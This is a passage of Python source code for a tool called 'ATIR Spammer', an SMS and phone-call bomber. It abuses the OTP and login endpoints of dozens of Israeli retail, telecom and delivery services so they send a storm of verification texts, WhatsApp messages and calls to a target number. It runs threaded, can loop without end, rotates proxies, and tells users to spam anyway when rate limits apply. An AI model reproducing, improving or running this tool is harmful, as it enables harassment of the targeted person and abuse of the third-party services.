    else:
        intl_phone = f'+972{_digits}'
    payload = {'phone': intl_phone, 'type': 'sms', 'authcode': '{"ct":"Fw3VdyJbDlJ90uu4lmX3+T6oVDl2Xb3kAYqI0mrARKQExY+o2G2sdqOdagS7yv8O","iv":"0098c395e859beabda39d6b2a0fe57e7","s":"f0a2295a1754692d"}'}
    return fire_request('POST', 'https://pointotp-bhece6gqa2c8c6cg.westeurope-01.azurewebsites.net/proxy.php', json_data=payload, referer='https://pointotp-bhece6gqa2c8c6cg.westeurope-01.azurewebsites.net/', proxies=proxies)

def send_sms_pinkapp_otp(phone_number, proxies):
    payload = {'phone': phone_number, 'action': 'sendOtp'}
    return fire_request('POST', 'https://biz.pinkapp.co.il/office/ajax/login/otp.php', json_data=payload, referer='https://biz.pinkapp.co.il/', proxies=proxies)

def send_sms_ok2go_whatsapp(phone_number, proxies):
    _digits = re.sub('\\D', '', str(phone_number))
    if _digits.startswith('972'):
        p972 = _digits
    elif _digits.startswith('0'):
        p972 = '972' + _digits[1:]
    else:
        p972 = '972' + _digits
    payload = {'number': p972, 'msg': 'קוד אימות להתחברות למערכת אוקייטוגו: 96325'}
    return fire_request('POST', 'https://clocklb.ok2go.co.il/israel_registration/proxy/sendmsg.php/Whatsapp/SendWhatsappMsg', json_data=payload, referer='https://clocklb.ok2go.co.il/', proxies=proxies)

def send_sms_ok2go_sms(phone_number, proxies):
    _digits = re.sub('\\D', '', str(phone_number))
    if _digits.startswith('972'):
        p972 = _digits
    elif _digits.startswith('0'):
        p972 = '972' + _digits[1:]
    else:
        p972 = '972' + _digits
    payload = {'messagestring': 'קוד אימות להתחברות למערכת אוקייטוגו: 96325', 'phonelist': p972}
    return fire_request('POST', 'https://clocklb.ok2go.co.il/israel_registration/proxy/sendmsg.php/AppSendSms/SendSms', json_data=payload, referer='https://clocklb.ok2go.co.il/', proxies=proxies)

def send_sms_myinvite(phone_number, proxies):
    data = {'action': 'myinvite_login_member', 'data': '{"user":"' + phone_number + '","password":""}', 'nonce': '5a7971bab0'}
    return fire_request('POST', 'https://myinvite.co.il/wp-admin/admin-ajax.php', data=data, referer='https://myinvite.co.il/', proxies=proxies)

def send_sms_winner_otp(phone_number, proxies):
    payload = {'mobile': phone_number, 'callme': False}
    return fire_request('POST', 'https://www.winner.co.il/api/v2/publicapi/SendOtp', json_data=payload, referer='https://www.winner.co.il/', proxies=proxies)

def send_sms_quickfood(phone_number, proxies):
    payload = {'phone': phone_number}
    return fire_request('POST', 'https://quickfood.co.il/api/v1/merchant/auth/otp/request', json_data=payload, referer='https://quickfood.co.il/', proxies=proxies)

def send_sms_rexail_y_delivery(phone_number, proxies):
    headers = {'User-Agent': generate_user_agent(), 'x-website': 'eyJhbGciOiJkaXIiLCJlbmMiOiJBMTI4Q0JDLUhTMjU2In0..itVHbrD7INCMUKY1YBsaLg.R_eJQpopM18i_HW7CSMNx9jR7BhZc3oZhks9w_89g0fGMn5tLM1gGDTUeXyX3CQSN1b22g6lzgan-RtC4oGZkNpbLvSTqIBW8ydOpH9S2dW7x-O4IMZsV8-C6_MHjWqt.b_mXHr-J2wEonW3s_67r2Q', 'x-source-platform': 'Retailer-Website', 'device-id': '4970217b1cc000ce88a72d8ca60eacda'}
    payload = {'cellPhone': phone_number}
    return requests.post('https://client-il.rexail.com/client/apply-for-authentication', headers=headers, json=payload, timeout=1, verify=False, proxies=proxies)

def send_sms_rexail_y_delivery_whatsapp(phone_number, proxies):
    headers = {'User-Agent': generate_user_agent(), 'x-website': 'eyJhbGciOiJkaXIiLCJlbmMiOiJBMTI4Q0JDLUhTMjU2In0..itVHbrD7INCMUKY1YBsaLg.R_eJQpopM18i_HW7CSMNx9jR7BhZc3oZhks9w_89g0fGMn5tLM1gGDTUeXyX3CQSN1b22g6lzgan-RtC4oGZkNpbLvSTqIBW8ydOpH9S2dW7x-O4IMZsV8-C6_MHjWqt.b_mXHr-J2wEonW3s_67r2Q', 'x-source-platform': 'Retailer-Website', 'device-id': '4970217b1cc000ce88a72d8ca60eacda'}
    payload = {'cellPhone': phone_number, 'selectedAuthenticationMethod': 'WHATSAPP'}
    return requests.post('https://client-il.rexail.com/client/apply-for-authentication', headers=headers, json=payload, timeout=1, verify=False, proxies=proxies)


# Functions list - CALLS PRIORITY (govisit first), then SMS
BASE_FUNCTIONS = [
    # CALL APIs - prioritized (govisit first), use WebShare proxy
    send_call_govisit, send_call_mishloha, send_call_wecar,
    send_call_freshuk, send_call_wesure,
    # ZYGO APIs (use WebShare proxy)
    send_sms_zygo_new, send_sms_zygo_whatsapp_new,
    send_sms_zygo, send_sms_zygo_whatsapp,
    # WeCar APIs
    send_sms_wecar_whatsapp,
    # Riseup APIs
    send_sms_riseup_voice, send_sms_riseup_whatsapp, send_sms_riseup_sms,
    # Selector APIs
    send_sms_selector, send_sms_selector_whatsapp,
    # GoVisit SMS
    send_sms_govisit,
    # Other APIs
    send_sms_topten, send_sms_getstatus, send_sms_yochananof_graphql,
    send_sms_shlish, send_sms_shlish_whatsapp,
    # Existing SMS APIs
    send_sms_urbanica, send_sms_nine_west, send_sms_myofer, send_sms_globes,
    send_sms_hoodies, send_sms_intima, send_sms_speedo, send_sms_electra,
    send_sms_bonita, send_sms_femina, send_sms_urbanica_alt1,
    send_sms_urbanica_alt2, send_sms_crazyline, send_sms_joedelek,
    send_sms_kikocosmetics, send_sms_victoriassecret, send_sms_steimatzky,
    send_sms_urbanica_4, send_sms_dutyfree, send_sms_electra_air,
    send_sms_gomobile, send_sms_loveme, send_sms_ronenchen_new,
    send_sms_ronenchen, send_sms_noyhasade_new, send_sms_carwiz,
    send_sms_10bis, send_sms_cottonet, send_sms_zipnet,
    send_sms_coverai_exists, send_sms_coverai_otp, send_sms_coverai_marketing,
    send_sms_shekem_df, send_sms_histadrut_new,
    send_sms_freshuk, send_sms_freshuk_whatsapp,
    send_sms_freetv, send_sms_keyz, send_sms_storyonline_new,
    send_sms_pink_biz, send_sms_ace, send_sms_castro,
    send_sms_emanuel, send_sms_nautica, send_sms_gali, send_sms_papaya,
    send_sms_emporium, send_sms_golf_kids, send_sms_noizz, send_sms_golf_co,
    send_sms_delta, send_sms_sacara, send_sms_golbary, send_sms_aldo,
    send_sms_stepin, send_sms_timberland, send_sms_lee_cooper,
    send_sms_carolina_lemke, send_sms_yves_rocher, send_sms_naot,
    send_sms_housemen, send_sms_mishloha,
    send_sms_rebar,
    send_sms_american_eagle, send_sms_sapporo, send_sms_pink,
    send_sms_jr_duty_free, send_sms_yochananof, send_sms_hamal,
    send_sms_myoffer, send_sms_cotton, send_sms_myorder, send_sms_kashcash,
    send_sms_himami, send_sms_golda,
    send_sms_candid, send_sms_papajohns, send_sms_wesure,
    send_sms_burgeranch, send_sms_bfresh, send_sms_pizzahut,
    send_sms_japanjapan, send_sms_bethaful, send_sms_furmans,
    send_sms_burgerking, send_sms_alonzo, send_sms_fix, send_sms_jackkuba,
    send_sms_pizzax,
        send_sms_onot, send_sms_golf, send_sms_bath_and_body_works, send_sms_panta_rei, send_sms_textme, send_sms_pulseem, send_sms_019_sms, send_sms_sms4free, send_sms_jemix, send_sms_call2all, send_sms_call2all_ws, send_sms_citycar_sms, send_sms_citycar_voice, send_sms_atmos_sms_1, send_sms_atmos_voice_1, send_sms_atmos_sms_2, send_sms_atmos_voice_2, send_sms_atmos_sms_3, send_sms_atmos_voice_3, send_sms_atmos_sms_4, send_sms_atmos_voice_4, send_sms_netfree, send_sms_claude_ai, send_sms_oshioshi, send_sms_freeivr_valid, send_sms_freeivr_originate, send_sms_mitmachim, send_sms_voicenter_click2call, send_sms_voicenter_dialer, send_sms_inforu_voice, send_sms_yemot, send_sms_israel_number, send_sms_bezeq_myapi, send_sms_pelephone, send_sms_cellcom, send_sms_partner, send_sms_hot_mobile, send_sms_shufersal, send_sms_rami_levy, send_sms_mcdonalds, send_sms_payngo, send_sms_tami4, send_sms_teva_naot, send_sms_american_laser, send_sms_joe_delek, send_sms_spices_online, send_sms_fox_home, send_sms_blendo, send_sms_jungle_club, send_sms_magic_etl, send_sms_care_glasses, send_sms_zygo_auth, send_sms_femina_auth, send_sms_hopon, send_sms_laline, send_sms_go_mobile, send_sms_trusty, send_sms_super_pharm, send_sms_ivory, send_sms_house_men, send_sms_zipnet_otp, send_sms_dutyfree_graphql, send_sms_coverai_analytics, send_sms_histadrut_otp, send_sms_dreamax_otp, send_sms_keyz_cognito, send_sms_loveme_token, send_sms_hi_mami_otp, send_sms_rexail_otp, send_sms_rexail_whatsapp, send_sms_zest_otp, send_sms_bonitademas_otp, send_sms_chitadelivery_send, send_sms_chitadelivery_resend, send_sms_point_otp, send_sms_pinkapp_otp, send_sms_ok2go_whatsapp, send_sms_ok2go_sms, send_sms_myinvite, send_sms_winner_otp, send_sms_quickfood, send_sms_rexail_y_delivery, send_sms_rexail_y_delivery_whatsapp,
]

def main():
    parser = argparse.ArgumentParser(description='ATIR Spammer')
    parser.add_argument('--phone', type=str, default=None, help='Phone number')
    parser.add_argument('--iterations', type=int, default=None, help='Number of iterations (0 for infinite)')
    parser.add_argument('--seconds', type=int, default=None, help='Run for N seconds')
    parser.add_argument('--proxies', action='store_true', help='Use proxies from file')
    parser.add_argument('--no-banner', action='store_true', help='Skip banner')
    parser.add_argument('--output', type=str, default=None, help='Output JSON file for results')
    args = parser.parse_args()

    if args.phone and (args.iterations is not None or args.seconds is not None):
        phone_number = args.phone
        use_proxies = args.proxies
        proxies_list = load_proxies('proxies.txt') if use_proxies else []
        if use_proxies and not proxies_list:
            print('[!] No proxies found, running without proxies...')
            use_proxies = False
        warnings.filterwarnings('ignore')
        if not args.no_banner:
            if _is_webshare_valid():
                print('[+] WebShare proxy: VALID')
            else:
                print('[!] WebShare proxy: INVALID')
        base_functions = BASE_FUNCTIONS
        success_count = 0
        failed_count = 0
        current_iteration = 0
        start_time = time.time()
        time_limit = args.seconds if args.seconds else None
        iter_limit = args.iterations if args.iterations else None

        print('💥 BOMBING STARTED! SENDING CALL/SMS STORM! 💥\n')
        try:
            with concurrent.futures.ThreadPoolExecutor(max_workers=len(BASE_FUNCTIONS)) as executor:
                func_cycle = itertools.cycle(base_functions)
                pending = set()
                for _ in range(len(BASE_FUNCTIONS)):
                    func = next(func_cycle)
                    pending.add(executor.submit(send_task, func, phone_number, proxies_list, use_proxies))

                while True:
                    done, pending = concurrent.futures.wait(pending, return_when=concurrent.futures.FIRST_COMPLETED, timeout=0.5)
                    if not done:
                        if time_limit and (time.time() - start_time) >= time_limit:
                            break
                        if iter_limit and current_iteration >= iter_limit:
                            break
                        continue
                    batch_success = 0
                    for future in done:
                        result = future.result()
                        if result and result.get('status') == 'success':
                            batch_success += 1
                    success_count += batch_success
                    failed_count += len(done) - batch_success
                    current_iteration += len(done)
                    # Write real-time progress
                    if args.output:
                        try:
                            with open(args.output, 'w') as pf:
                                json.dump({'success': success_count, 'failed': failed_count, 'total': success_count + failed_count, 'elapsed': round(time.time() - start_time, 1)}, pf)
                        except:
                            pass
                    if time_limit and (time.time() - start_time) >= time_limit:
                        break
                    if iter_limit and current_iteration >= iter_limit:
                        break
                    for _ in range(len(done)):
                        func = next(func_cycle)
                        pending.add(executor.submit(send_task, func, phone_number, proxies_list, use_proxies))

                for f in pending:
                    f.cancel()
        except KeyboardInterrupt:
            print('\n\n[!] STOPPED BY USER!')
        finally:
            elapsed = time.time() - start_time
            print('\n\n════════════════════════════════════════════════════════════')
            print('[📊] FINAL STATS:')
            print(f'  ✅ SUCCESS: {success_count}')
            print(f'  ❌ FAILED: {failed_count}')
            print(f'  💀 TOTAL: {success_count + failed_count}')
            print(f'  ⏱️ TIME: {elapsed:.1f}s')
            print('════════════════════════════════════════════════════════════')
            if args.output:
                with open(args.output, 'w') as f:
                    json.dump({'success': success_count, 'failed': failed_count, 'total': success_count + failed_count, 'elapsed': round(elapsed, 1)}, f)
        return

    os.system('chcp 65001 >nul' if os.name == 'nt' else '')
    os.system('color 0' if os.name == 'nt' else '')
    os.system('cls' if os.name == 'nt' else 'clear')
    print("""
--        |     |''||''| '||' '||''|.   _  .|'''.|  '||''|.      |     '||    ||' '||    ||' '||''''|  '||''|.   
--       |||       ||     ||   ||   ||     ||..  '   ||   ||    |||     |||  |||   |||  |||   ||  .     ||   ||  
--      |  ||      ||     ||   ||''|'       ''|||.   ||...|'   |  ||    |'|..'||   |'|..'||   ||''|     ||''|'   
--     .''''|.     ||     ||   ||   |.    .     '||  ||       .''''|.   | '|' ||   | '|' ||   ||        ||   |.  
--    .|.  .||.   .||.   .||. .||.  '|'   |'....|'  .||.     .|.  .||. .|. | .||. .|. | .||. .||.....| .||.  '|' 
--                                                                                                               
--                                                                                                               
    """)
    print('\n               --- ATIR SPAMMER --- \n')
    print('''
╔══════════════════════════════════════════════════════════════════════════╗
║ 1. STANDARD (NO PROXIES)    | 2. PROXIES (FILE)      | 3. SETTINGS      ║
║ 4. API TEST (TEST ALL)                          ║
╚══════════════════════════════════════════════════════════════════════════╝
    ''')
    choice = input('[?] Enter your choice: ').strip()
    
    if choice == '3':
        os.system('cls' if os.name == 'nt' else 'clear')
        print('''
   _____ _______ _______ _    _ _______ _     _ 
  / ____|__   __|__   __| |  | |__   __| |   | |
 | |       | |     | |  | |  | |  | |  | |   | |
 | |       | |     | |  | |  | |  | |  | |   | |
 | |____   | |     | |  | |__| |  | |  | |___| |
  \_____|  |_|     |_|   \____/   |_|   \_____/ 
        ''')
        print('\n               ---  SETTINGS --- \n')
        print('[+] Created by: Kirogamerop (mavr09092160)')
        print('[!] Proxies: place proxies in proxies.txt, one per line, format: http://ip:port or http://user:pass@ip:port')
        print('[*] Press ENTER to go back to menu...')
        input()
        os.system('cls' if os.name == 'nt' else 'clear')
        return
    
    if choice == '4':
        os.system('cls' if os.name == 'nt' else 'clear')
        print('\n[🔍] API TEST MODE - Testing all APIs...\n')
        phone_number = input('[?] Enter phone number (05XXXXXXXX): ').strip()
        if not phone_number:
            phone_number = '0541234567'
        
        use_proxies = False
        proxies_list = []
        if choice == '2':
            use_proxies = True
            proxies_list = load_proxies('proxies.txt')
        
        warnings.filterwarnings('ignore')
        
        # Test WebShare proxy
        ws_valid = _is_webshare_valid()
        if ws_valid:
            print('[+] WebShare proxy: VALID')
        else:
            print('[!] WebShare proxy: INVALID (calls/Zygo/Selector will fall back to no-proxy)')
        
        # Test each function
        test_results = []
        with concurrent.futures.ThreadPoolExecutor(max_workers=50) as executor:
            futures = {executor.submit(send_task, func, phone_number, proxies_list, use_proxies): func.__name__.replace('send_sms_', '').replace('send_call_', '').replace('_', ' ').upper()
                       for func in base_functions}
            test_pbar = tqdm(total=len(futures), desc='Testing APIs', unit='fn', mininterval=0, dynamic_ncols=True,
                            bar_format='{l_bar}{bar}| {n_fmt}/{total_fmt} [{elapsed}] {postfix}')
            for future in concurrent.futures.as_completed(futures):
                result = future.result()
                source = futures[future]
                is_success = result and result.get('status') == 'success'
                code = result.get('code') if result else None
                test_results.append((source, is_success, code))
                test_pbar.set_postfix({'✅': sum(1 for _, s, _ in test_results if s), 
                                       '❌': sum(1 for _, s, _ in test_results if not s)})
                test_pbar.update(1)
            test_pbar.close()
        
        # Sort and display results
        print('\n' + '='*70)
        print('[📊] API TEST RESULTS:')
        print('='*70)
        
        working = [(s, c) for s, ok, c in test_results if ok]
        failing = [(s, c) for s, ok, c in test_results if not ok]
        
        print(f'\n[✅] WORKING ({len(working)}):')
        for source, code in sorted(working):
            print(f'    {source}')
        
        print(f'\n[❌] FAILING ({len(failing)}):')
        for source, code in sorted(failing):
            code_str = f' (HTTP {code})' if code else ''
            print(f'    {source}{code_str}')
        
        print('\n' + '='*70)
        print(f'[💀] TOTAL: {len(test_results)} | WORKING: {len(working)} | FAILING: {len(failing)}')
        print('='*70)
        print('\n[*] NOTE: APIs that failed may be rate-limited. Use option 1 or 2 to spam anyway.')
        print('[*] Press ENTER to go back to menu...')
        input()
        os.system('cls' if os.name == 'nt' else 'clear')
        return

    phone_number = input('[?] Enter phone number (05XXXXXXXX): ').strip()
    iterations_input = input('[?] Enter number of iterations (0 for infinite): ').strip()
    try:
        max_iterations = int(iterations_input)
    except:
        max_iterations = 0
    
    use_proxies = False
    proxies_list = []
    if choice == '2':
        use_proxies = True
        proxies_list = load_proxies('proxies.txt')
        if not proxies_list:
            print('[!] No proxies found in proxies.txt, running without proxies...')
            use_proxies = False
        else:
            print(f'[+] Loaded {len(proxies_list)} proxies from proxies.txt')

    warnings.filterwarnings('ignore')
    
    if _is_webshare_valid():
        print('[+] WebShare proxy: VALID')
    else:
        print('[!] WebShare proxy: INVALID (407) - calls/Zygo/Selector fall back to no-proxy')
        print('[!] Get fresh credentials from https://proxy.webshare.io/dashboard/proxy')
    
    os.system('cls' if os.name == 'nt' else 'clear')
    
    base_functions = BASE_FUNCTIONS
        
    success_count = 0
    failed_count = 0
    current_iteration = 0
    print('💥 BOMBING STARTED! SENDING CALL/SMS STORM! 💥\n')
    
    try:
        with concurrent.futures.ThreadPoolExecutor(max_workers=len(BASE_FUNCTIONS)) as executor:
            total = max_iterations if max_iterations > 0 else None
            pbar = tqdm(total=total, desc='Bombing', unit='req', mininterval=0.1, dynamic_ncols=True,
                       bar_format='{l_bar}{bar}| {n_fmt} [{elapsed}<{remaining}] {postfix}')
            
            if max_iterations > 0:
                # Finite mode: continuous submission
                func_cycle = itertools.cycle(base_functions)
                pending = set()
                for _ in range(1500):
                    func = next(func_cycle)
                    pending.add(executor.submit(send_task, func, phone_number, proxies_list, use_proxies))
                
                while pending:
                    done, pending = concurrent.futures.wait(pending, return_when=concurrent.futures.FIRST_COMPLETED, timeout=0.5)
                    if not done:
                        continue
                    batch_success = 0
                    for future in done:
                        result = future.result()
                        if result and result.get('status') == 'success':
                            batch_success += 1
                        if current_iteration >= max_iterations:
                            break
                    success_count += batch_success
                    failed_count += len(done) - batch_success
                    current_iteration += len(done)
                    pbar.update(len(done))
                    pbar.set_postfix({'✅': success_count, '❌': failed_count})
                    if current_iteration >= max_iterations:
                        break
                    for _ in range(len(done)):
                        func = next(func_cycle)
                        pending.add(executor.submit(send_task, func, phone_number, proxies_list, use_proxies))
            else:
                # Infinite mode: continuous submission, no cooldown, runs until Ctrl+C
                func_cycle = itertools.cycle(base_functions)
                pending = set()
                for _ in range(1500):
                    func = next(func_cycle)
                    pending.add(executor.submit(send_task, func, phone_number, proxies_list, use_proxies))

                while True:
                    done, pending = concurrent.futures.wait(pending, return_when=concurrent.futures.FIRST_COMPLETED, timeout=0.5)
                    if not done:
                        continue
                    batch_success = 0
                    for future in done:
                        result = future.result()
                        if result and result.get('status') == 'success':
                            batch_success += 1
                    success_count += batch_success
                    failed_count += len(done) - batch_success
                    current_iteration += len(done)
                    if args.output:
                        try:
                            with open(args.output, 'w') as pf:
                                json.dump({'success': success_count, 'failed': failed_count, 'total': success_count + failed_count, 'elapsed': round(time.time() - start_time, 1)}, pf)
                        except:
                            pass
                    pbar.update(len(done))
                    pbar.set_postfix({'✅': success_count, '❌': failed_count})
                    for _ in range(len(done)):
                        func = next(func_cycle)
                        pending.add(executor.submit(send_task, func, phone_number, proxies_list, use_proxies))
            
            for f in pending if max_iterations > 0 else []:
                f.cancel()
            pbar.close()
    
    except KeyboardInterrupt:
        try:
            pbar.close()
        except:
            pass
        print('\n\n[!] STOPPED BY USER!')
        os._exit(0)
    
    print('\n\n════════════════════════════════════════════════════════════')
    print('[📊] FINAL STATS:')
    print(f'  ✅ SUCCESS: {success_count}')
    print(f'  ❌ FAILED: {failed_count}')
    print(f'  💀 TOTAL: {success_count + failed_count}')
    print('════════════════════════════════════════════════════════════')

if __name__ == '__main__':
    main()